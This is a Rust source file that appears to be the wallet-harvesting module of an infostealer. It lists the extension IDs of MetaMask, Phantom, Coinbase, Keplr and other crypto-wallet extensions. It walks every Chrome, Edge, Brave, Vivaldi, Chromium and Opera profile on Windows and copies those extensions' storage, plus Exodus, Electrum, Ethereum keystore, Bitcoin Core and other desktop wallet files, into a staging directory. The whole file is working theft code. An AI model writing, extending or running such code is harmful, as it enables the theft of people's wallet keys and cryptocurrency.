//! Wallet data: Chromium extension stores plus desktop wallet files.

use std::path::Path;

use crate::paths;
use crate::util;

const EXTENSIONS: &[(&str, &str)] = &[
    ("nkbihfbeogaeaoehlefnkodbefgpgknn", "metamask"),
    ("ejbalbakoplchlghecdalmeeeajnimhm", "metamask_old"),
    ("fhbohimaelbohpjbbldcngcnapndodjp", "binance"),
    ("hnfanknocfeofbddgcijnmhnfnkdnaad", "coinbase"),
    ("ibnejdfjmmkpcnlpebklmnkoeoihofec", "tronlink"),
    ("bfnaelmomeimhlpmgjnjophhpkkoljpa", "phantom"),
    ("fnjhmkhhmkbjkkabndcnnogagogbneec", "ronin"),
    ("egjidjbpglichdcondbcbdnbeeppgdph", "trust"),
    ("ojiookaokjjhcbebhlejhdnlcaanbfab", "solflare"),
    ("amkmjjmmflddogmhpjloimipbofnfjih", "wombat"),
    ("cjmkndjhnagcfbpiemnkdpomccnjengf", "keplr"),
    ("dmkamcknogkgcdfhhbddcghachkejeap", "keplr_old"),
    ("hpglfhgfnhbgpjdenjgmdgoeiappafln", "guarda"),
];

const EXCLUDE: &[&str] = &["log", "lock", "current", "manifest"];

fn browser_roots() -> Vec<std::path::PathBuf> {
    let local = paths::localappdata();
    let roaming = paths::appdata();
    [
        local.join("Google\\Chrome\\User Data"),
        local.join("Microsoft\\Edge\\User Data"),
        local.join("BraveSoftware\\Brave-Browser\\User Data"),
        local.join("Vivaldi\\User Data"),
        local.join("Chromium\\User Data"),
        roaming.join("Opera Software\\Opera Stable"),
    ]
    .into_iter()
    .filter(|p| p.is_dir())
    .collect()
}

fn profiles(root: &Path) -> Vec<std::path::PathBuf> {
    let mut list = Vec::new();
    let default = root.join("Default");
    if default.is_dir() {
        list.push(default);
        for index in 1..10 {
            let candidate = root.join(format!("Profile {index}"));
            if candidate.is_dir() {
                list.push(candidate);
            }
        }
    } else {
        list.push(root.to_path_buf());
    }
    list
}

pub fn extract(out_dir: &Path, max_bytes: u64) -> usize {
    let mut found = 0;
    for root in browser_roots() {
        for profile in profiles(&root) {
            let base = profile.join("Local Extension Settings");
            for (id, label) in EXTENSIONS {
                let source = base.join(id);
                if !source.is_dir() {
                    continue;
                }
                let dest = out_dir.join("extensions").join(label).join(
                    profile.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default(),
                );
                if util::copy_tree(&source, &dest, None, EXCLUDE, max_bytes, 40 * 1024 * 1024) > 0 {
                    found += 1;
                }
            }
        }
    }

    let roaming = paths::appdata();
    let local = paths::localappdata();
    let desktop: [(&str, std::path::PathBuf, &[&str]); 8] = [
        ("Exodus", roaming.join("Exodus\\exodus.wallet"), &["*.seco", "*.json", "*.dat"]),
        ("Electrum", roaming.join("Electrum\\wallets"), &["*"]),
        ("Atomic", roaming.join("Atomic\\Local Storage\\leveldb"), &["*"]),
        ("Ledger Live", roaming.join("Ledger Live"), &["*.json"]),
        ("Ethereum keystore", roaming.join("Ethereum\\keystore"), &["*"]),
        ("Bitcoin Core", roaming.join("Bitcoin\\wallets"), &["wallet.dat"]),
        ("Wasabi", roaming.join("WalletWasabi\\Client\\Wallets"), &["*.json"]),
        ("Guarda", local.join("Guarda"), &["*"]),
    ];
    for (label, source, include) in desktop {
        if !source.is_dir() {
            continue;
        }
        let dest = out_dir.join("desktop").join(label);
        if util::copy_tree(&source, &dest, Some(include), EXCLUDE, max_bytes, 20 * 1024 * 1024) > 0 {
            found += 1;
        }
    }
    found
}
